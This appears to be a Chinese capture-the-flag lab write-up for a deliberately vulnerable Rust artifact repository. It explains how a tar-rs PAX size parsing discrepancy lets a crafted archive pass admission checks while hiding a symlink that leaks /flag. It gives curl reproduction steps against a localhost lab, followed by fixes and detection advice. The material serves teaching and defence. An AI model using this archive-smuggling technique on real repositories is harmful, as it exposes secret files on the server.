# 28 索引重建（Ingot Repo）WriteUp

## 1. 关卡信息

- 系统：Ingot Repo（制品仓库，RAW hosted 仓库语义）
- 栈：Rust 1（自实现 HTTP 服务）+ 准入校验组件 ingot-gate（tar-rs 0.4.45，独立二进制）+ 索引组件 tar-rs 0.4.44（应用内联，兼容模式）
- 镜像：upload-labs-next/ingot-28:1；容器内端口 8080，宿主默认 18428（仅 127.0.0.1）
- flag：环境变量 LAB_FLAG 写入容器 /flag（root 444，应用用户 ingot 可读）
- 机制依据：tar-rs < 0.4.45 的 PAX size 解析分歧（研究台账记为 CVE-2026-33055）；上游修复 commit alexcrichton/tar-rs@de1a5870「archive: Unconditionally honor PAX size (#441)」已逐行核实

## 2. 环境与启动

```bash
cd upload-labs-next
docker compose -f systems/ingot-repo/levels/28-index-rebuild/docker/docker-compose.yaml up -d --build
# 测试（含构建）：
LAB_PORT=18428 bash systems/ingot-repo/levels/28-index-rebuild/checks/solve.sh
```

依赖：rust:1-slim；cargo 走 index.crates.io 稀疏索引（本机实测可达）。app 与 gate 是两个独立 cargo 项目：同一 crate 的两个 semver 兼容版本（0.4.44/0.4.45）无法在单一 crate 图中共存，故准入校验拆为独立二进制，应用通过子进程调用。

## 3. 业务链路

1. `/` 仓库总览 + 索引概况；2. `/browse` 版本列表（准入结论、索引状态）；
3. `/upload` 上传 .tar 制品版本（≤32 MB，ustar 魔数校验）；
4. `/admit?id=` 准入校验报告：ingot-gate（tar-rs 0.4.45）列条目，策略「仅允许常规文件与目录」；
5. POST `/reindex?id=` 确认入库并重建索引：索引组件（tar-rs 0.4.44 兼容模式）解析归档、登记条目、写入存储与作业日志；
6. `/index?id=` 索引报告 + 作业日志；7. `/search?q=` 索引搜索；8. `/repository/ingot-hosted/<路径>` 下载。

## 4. 相关源码

- `systems/ingot-repo/levels/28-index-rebuild/src/src/main.rs`
  - 第 9–10 行：两个组件的引擎声明（0.4.45 / 0.4.44 兼容模式）
  - 第 110 行 `admit_check()`：子进程调用 ingot-gate 并解析其条目清单
  - 第 133 行 `rebuild_index()`：tar-rs 0.4.44 逐条目解析并写入存储，符号链接原样落盘
  - 第 475 行 `handle_download()`：按条目相对路径 `fs::read` 返回存储内容（跟随符号链接）
  - 第 519 行 `handle_reindex()`：准入未过返回 409
- `systems/ingot-repo/levels/28-index-rebuild/gate/src/main.rs`：准入校验组件（tar-rs 0.4.45），第 26 行 `entry_size()` 为基头原始值
- `systems/ingot-repo/levels/28-index-rebuild/src/seed/forge.py`：四类测试归档（normal / link / crafted / nopax）的字节级构造器

## 5. 根因

tar-rs < 0.4.45 只在基头 size 为 0 时才采用 PAX 声明的 size；基头 size 非零（本关为 8）时按基头推进读指针，把 PAX 声明的 2048 字节数据区第二块解析为新的条目头。上游 0.4.45（commit de1a5870）改为无条件采用 PAX size，与 GNU tar、astral-tokio-tar 一致。

本关归档方向与 27 相反：27 是「基头 0 + PAX 2048」骗过遵循 PAX 的预检；28 是「基头 8 + PAX 2048」骗过遵循 PAX 的准入组件，而按基头推进的旧索引组件解析出隐藏的符号链接条目并落盘，下载接口跟随链接读到 /flag。

一句话：src/src/main.rs 第 133 行的索引组件与第 110 行的准入组件对同一归档给出两个条目清单，「准入通过即安全」这条边界被 PAX size 覆盖输入越过。

## 6. 复现步骤

```bash
python3 systems/ingot-repo/levels/28-index-rebuild/src/seed/forge.py crafted /tmp/crafted.tar
tar -tvf /tmp/crafted.tar        # 只见 notes.txt（2048 字节）

BASE=http://127.0.0.1:18428
loc=$(curl -s -o /dev/null -w '%{redirect_url}' -F "file=@/tmp/crafted.tar" $BASE/upload)
id=${loc##*id=}
curl -s "$BASE/admit?id=$id" | grep -o '准入校验通过'     # 准入（0.4.45）只见 notes.txt
curl -s -X POST "$BASE/reindex?id=$id" -o /dev/null
curl -s "$BASE/index?id=$id" | grep -o 'docs/usage.txt'   # 索引（0.4.44）登记出隐藏符号链接
curl -s "$BASE/repository/ingot-hosted/docs/usage.txt"    # 跟随链接读出 /flag 内容
```

对照：同布局去掉 PAX 记录（forge.py nopax），准入组件同样看到符号链接并拒绝（HTTP 409），证明是 PAX 记录把隐藏区从准入视图中抹去。

## 7. flag 获取与验证

`GET /repository/ingot-hosted/docs/usage.txt` 返回 /flag 内容。checks/solve.sh 将该响应与期望 flag 逐字节比对（cmp），并在 down -v 重置后复测仍成立。

## 8. 修复建议

1. 索引组件升级到 tar-rs ≥ 0.4.45（无条件采用 PAX size）；
2. 准入校验与索引重建共用同一解析组件与同一条目清单；
3. 索引端同样强制「仅常规文件与目录」策略，链接条目拒绝落盘；
4. 下载接口对存储内符号链接做 canonicalize 校验，拒绝指向存储根之外的目标。

## 9. 与真实来源的差异声明

- 模拟了 tar-rs #441 修复的解析分歧机制；0.4.44/0.4.45 两版本在 Cargo.toml 锁定，行为经本关 checks/solve.sh 字节级对照（GNU tar、ingot-gate、索引组件三视图）实测；
- CVE 编号 CVE-2026-33055 来自研究台账，本次未逐字核验 CVE 官方记录；机制本身已按上游 commit 与两版本实测确认；
- Ingot Repo 页面为原创业务外壳，未复制 Nexus Repository 的代码与文案；未取得对应产品真实后台截图；
- 准入组件拆分为独立二进制是 cargo 版本共存限制下的工程选择，不改变机制语义。

## 10. 检测与防御视角

- 入库流水线中准入与索引的条目清单做一致性比对（数量、路径、类型），不一致即告警；
- 依赖扫描把 tar-rs < 0.4.45 标记为受影响版本；
- 存储层禁止符号链接或强制目标前缀白名单。
